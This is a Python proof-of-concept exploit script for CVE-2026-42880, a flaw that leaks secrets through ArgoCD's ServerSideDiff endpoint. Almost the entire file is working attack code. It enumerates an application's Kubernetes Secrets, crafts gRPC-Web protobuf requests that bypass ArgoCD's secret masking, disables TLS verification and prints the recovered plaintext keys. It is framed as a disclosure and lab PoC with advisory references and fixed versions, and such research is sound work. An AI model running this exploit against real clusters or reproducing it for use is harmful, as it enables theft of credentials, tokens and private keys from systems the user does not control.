#!/usr/bin/env python3
"""
CVE-2026-42880 — ArgoCD ServerSideDiff Secret Extraction PoC
=============================================================
Affected:  ArgoCD >= 3.2.0 / >= 3.3.0-rc1  (up to and including 3.3.8 / 3.2.10)
Fixed in:  ArgoCD 3.3.9 / 3.2.11

Root cause
----------
The /application.ApplicationService/ServerSideDiff gRPC endpoint returns the
raw Kubernetes SSA dry-run response (PredictedLive / NormalizedLive) without
calling hideSecretData().  The removeWebhookMutation() defence that normally
strips real Secret values is entirely skipped when the Application carries:

    argocd.argoproj.io/compare-options: IncludeMutationWebhook=true

Pre-conditions for a Secret's data to survive the dry-run
----------------------------------------------------------
The Secret's data fields must be owned by at least one field-manager OTHER
than argocd-controller.  When argocd-controller is the sole manager, SSA
garbage-collects those fields (because the submitted target manifest omits
them).  A second manager (e.g. kube-controller-manager for SA tokens, or
any kubectl/external apply) retains ownership, so the real values survive
and are returned in plaintext.

Usage
-----
    python poc.py <host> <token> <app-name> <project>

Example (minikube lab)
    python poc.py localhost:8080 eyJhbG... demo-app default

References
----------
    https://github.com/argoproj/argo-cd/security/advisories/GHSA-3v3m-wc6v-x4x3
    https://nvd.nist.gov/vuln/detail/CVE-2026-42880
    https://www.endorlabs.com/vulnerability/cve-2026-42880
"""

import base64
import http.client
import json
import ssl
import struct
import sys
import urllib.parse
from collections import defaultdict

# ---------------------------------------------------------------------------
# Protobuf / varint helpers (no external deps required)
# ---------------------------------------------------------------------------

def _encode_varint(v: int) -> bytes:
    out = []
    while v > 0x7F:
        out.append((v & 0x7F) | 0x80)
        v >>= 7
    out.append(v & 0x7F)
    return bytes(out)


def _encode_str(field: int, val: str) -> bytes:
    tag = (field << 3) | 2
    raw = val.encode()
    return _encode_varint(tag) + _encode_varint(len(raw)) + raw


def _encode_bytes(field: int, val: bytes) -> bytes:
    tag = (field << 3) | 2
    return _encode_varint(tag) + _encode_varint(len(val)) + val


def _encode_bool(field: int, val: bool) -> bytes:
    tag = (field << 3) | 0
    return _encode_varint(tag) + _encode_varint(1 if val else 0)


def _decode_varint(data: bytes, pos: int):
    val, shift = 0, 0
    while pos < len(data):
        b = data[pos]; pos += 1
        val |= (b & 0x7F) << shift
        shift += 7
        if not (b & 0x80):
            break
    return val, pos


def _decode_fields(data: bytes) -> dict:
    fields: dict = defaultdict(list)
    pos = 0
    while pos < len(data):
        tag, pos = _decode_varint(data, pos)
        wtype = tag & 0x07
        fnum  = tag >> 3
        if wtype == 0:
            val, pos = _decode_varint(data, pos)
            fields[fnum].append(val)
        elif wtype == 2:
            length, pos = _decode_varint(data, pos)
            fields[fnum].append(data[pos:pos + length])
            pos += length
        elif wtype == 5:
            fields[fnum].append(data[pos:pos + 4]); pos += 4
        elif wtype == 1:
            fields[fnum].append(data[pos:pos + 8]); pos += 8
        else:
            break
    return dict(fields)

# ---------------------------------------------------------------------------
# gRPC-Web framing
# ---------------------------------------------------------------------------

def _grpc_frame(payload: bytes) -> bytes:
    return b"\x00" + struct.pack(">I", len(payload)) + payload


def _decode_grpc_frames(data: bytes) -> list:
    frames, pos = [], 0
    while pos + 5 <= len(data):
        flag   = data[pos]
        length = struct.unpack(">I", data[pos + 1:pos + 5])[0]
        pos   += 5
        frames.append((flag, data[pos:pos + length]))
        pos   += length
    return frames

# ---------------------------------------------------------------------------
# HTTP helpers
# ---------------------------------------------------------------------------

def _make_conn(host: str, use_tls: bool):
    if use_tls:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode    = ssl.CERT_NONE
        host_part, _, port_part = host.partition(":")
        port = int(port_part) if port_part else 443
        return http.client.HTTPSConnection(host_part, port, context=ctx, timeout=15)
    host_part, _, port_part = host.partition(":")
    port = int(port_part) if port_part else 80
    return http.client.HTTPConnection(host_part, port, timeout=15)


def _rest_get(conn, path: str, token: str):
    conn.request("GET", path, headers={
        "Authorization": "Bearer " + token,
        "Accept":        "application/json",
    })
    resp = conn.getresponse()
    body = resp.read()
    if resp.status != 200:
        return None, f"HTTP {resp.status}: {body[:200].decode(errors='replace')}"
    return json.loads(body), None


def _grpc_post(conn, token: str, payload: bytes):
    conn.request(
        "POST",
        "/application.ApplicationService/ServerSideDiff",
        body=_grpc_frame(payload),
        headers={
            "Content-Type":   "application/grpc-web+proto",
            "Accept":         "application/grpc-web+proto",
            "X-Grpc-Web":    "1",
            "Authorization":  "Bearer " + token,
        },
    )
    resp = conn.getresponse()
    raw  = resp.read()
    if resp.status != 200:
        return None, f"HTTP {resp.status}: {raw[:200].decode(errors='replace')}"
    for flag, fdata in _decode_grpc_frames(raw):
        if flag == 0:
            return fdata, None
    return None, "No data frame in gRPC-Web response"

# ---------------------------------------------------------------------------
# Secret-masking detection
# ---------------------------------------------------------------------------

def _is_masked(value: str) -> bool:
    """ArgoCD replaces each secret byte with '+'; detect that pattern."""
    if not value:
        return True
    # Raw masked string
    if all(c == "+" for c in value):
        return True
    # Base64-encoded masked string
    try:
        decoded = base64.b64decode(value + "==").decode("utf-8", errors="replace")
        if decoded and all(c == "+" for c in decoded):
            return True
    except Exception:
        pass
    return False

# ---------------------------------------------------------------------------
# Main extraction logic
# ---------------------------------------------------------------------------

def extract_secrets(host: str, token: str, app_name: str, project: str,
                    use_tls: bool = False):
    conn = _make_conn(host, use_tls)

    # Step 1 — enumerate managed resources and find Secrets
    print(f"\n[*] Fetching managed resources for app '{app_name}' (project: {project}) ...")
    path = "/api/v1/applications/" + urllib.parse.quote(app_name) + "/managed-resources"
    data, err = _rest_get(conn, path, token)
    if err:
        print(f"[-] Failed to list managed resources: {err}")
        sys.exit(1)

    secrets = []
    for r in data.get("items", []):
        if r.get("kind") != "Secret":
            continue
        name       = r.get("name", "")
        namespace  = r.get("namespace", "")
        live_json  = r.get("liveState", "") or ""
        stype      = "Opaque"
        if live_json and live_json != "null":
            try:
                stype = json.loads(live_json).get("type", "Opaque")
            except Exception:
                pass
        secrets.append((name, namespace, stype, live_json))
        print(f"    [+] Found Secret  {namespace}/{name}  (type={stype})")

    if not secrets:
        print("[-] No Secrets found in this application's managed resources.")
        print("    Make sure the app is synced and manages at least one Secret.")
        sys.exit(0)

    print(f"\n[*] Attempting ServerSideDiff extraction on {len(secrets)} secret(s) ...")
    print(f"    (Exploit requires Application annotation: "
          f"argocd.argoproj.io/compare-options: IncludeMutationWebhook=true)\n")

    total_extracted = 0

    for sname, sns, stype, live_json in secrets:
        # Build a minimal target manifest — intentionally omit the 'data' field.
        # When argocd-controller is the sole field-manager, SSA dry-run would
        # garbage-collect those keys.  A second manager keeps them alive and
        # they leak in PredictedLive.
        target: dict = {
            "apiVersion": "v1",
            "kind":       "Secret",
            "metadata":   {"name": sname, "namespace": sns},
            "type":       stype,
        }

        # For SA tokens — copy kubernetes.io/* annotations so SSA accepts them
        if live_json and live_json != "null":
            try:
                live_annots = json.loads(live_json).get("metadata", {}).get("annotations", {})
                k8s_annots  = {k: v for k, v in live_annots.items()
                               if k.startswith("kubernetes.io/")}
                if k8s_annots:
                    target["metadata"]["annotations"] = k8s_annots
            except Exception:
                pass

        # TLS / docker secrets require placeholder keys to pass SSA validation
        if stype == "kubernetes.io/tls":
            target["data"] = {
                "tls.crt": base64.b64encode(b"PLACEHOLDER").decode(),
                "tls.key": base64.b64encode(b"PLACEHOLDER").decode(),
            }
        elif stype == "kubernetes.io/dockerconfigjson":
            target["data"] = {
                ".dockerconfigjson": base64.b64encode(b'{"auths":{}}').decode()
            }

        # Encode the ResourceDiffRequest protobuf message
        # Field layout (application.proto ResourceDiffQuery):
        #   1 = applicationName (string)
        #   3 = project         (string)
        #   4 = resourceDiff    (ResourceDiff, embedded message)
        #   5 = targetState     (string, JSON)
        # ResourceDiff fields:
        #   2 = kind       (string)
        #   3 = namespace  (string)
        #   4 = name       (string)
        #   6 = liveState  (string, JSON)
        #  12 = modified   (bool)
        lr = b""
        lr += _encode_str(2, "Secret")
        lr += _encode_str(3, sns)
        lr += _encode_str(4, sname)
        if live_json:
            lr += _encode_str(6, live_json)
        lr += _encode_bool(12, True)

        query = b""
        query += _encode_str(1, app_name)
        query += _encode_str(3, project)
        query += _encode_bytes(4, lr)
        query += _encode_str(5, json.dumps(target))

        try:
            conn = _make_conn(host, use_tls)
            resp_data, err = _grpc_post(conn, token, query)
        except Exception as e:
            print(f"  [!] {sns}/{sname}: connection error — {e}")
            continue

        if err:
            print(f"  [!] {sns}/{sname}: gRPC error — {err}")
            continue

        # Parse the ResourceDiff response
        # Response field 1 = repeated ResourceDiff
        # ResourceDiff field 5 = targetState (PredictedLive — contains real values)
        resp_fields = _decode_fields(resp_data)
        extracted_this = False

        for item_bytes in resp_fields.get(1, []):
            if not isinstance(item_bytes, bytes):
                continue
            ifields = _decode_fields(item_bytes)
            for raw in ifields.get(5, []):           # targetState / PredictedLive
                if not isinstance(raw, bytes):
                    continue
                try:
                    obj = json.loads(raw)
                except Exception:
                    continue
                if obj.get("kind") != "Secret":
                    continue
                secret_data = obj.get("data", {})
                if not secret_data:
                    continue

                real_keys: dict = {}
                for k, v in secret_data.items():
                    if _is_masked(v):
                        continue
                    try:
                        decoded = base64.b64decode(v + "==").decode("utf-8", errors="replace")
                    except Exception:
                        decoded = f"<binary: {v[:40]}>"
                    real_keys[k] = decoded

                if real_keys:
                    total_extracted += 1
                    extracted_this = True
                    print(f"  [!!!] EXTRACTED  {sns}/{sname}  ({stype})")
                    print(f"        {len(real_keys)}/{len(secret_data)} key(s) leaked:")
                    for k in sorted(real_keys):
                        preview = real_keys[k].replace("\n", "\\n")
                        if len(preview) > 120:
                            preview = preview[:120] + "..."
                        print(f"          {k}: {preview}")
                    print()

        if not extracted_this:
            print(f"  [-] {sns}/{sname}: no plaintext values recovered "
                  f"(sole field-manager or annotation not set on app)")

    print("-" * 60)
    if total_extracted:
        print(f"[!!!] CRITICAL: {total_extracted} secret(s) with real plaintext values extracted.")
    else:
        print("[=]  No secrets leaked.  Check that:")
        print("     1. The Application has  IncludeMutationWebhook=true")
        print("     2. At least one Secret has a second SSA field-manager")
        print("        (run step 05 script to inject one)")


def main():
    if len(sys.argv) < 5:
        print(__doc__)
        print("Usage: python poc.py <host:port> <token> <app-name> <project> [--tls]")
        sys.exit(1)

    host     = sys.argv[1]
    token    = sys.argv[2]
    app_name = sys.argv[3]
    project  = sys.argv[4]
    use_tls  = "--tls" in sys.argv

    extract_secrets(host, token, app_name, project, use_tls)


if __name__ == "__main__":
    main()
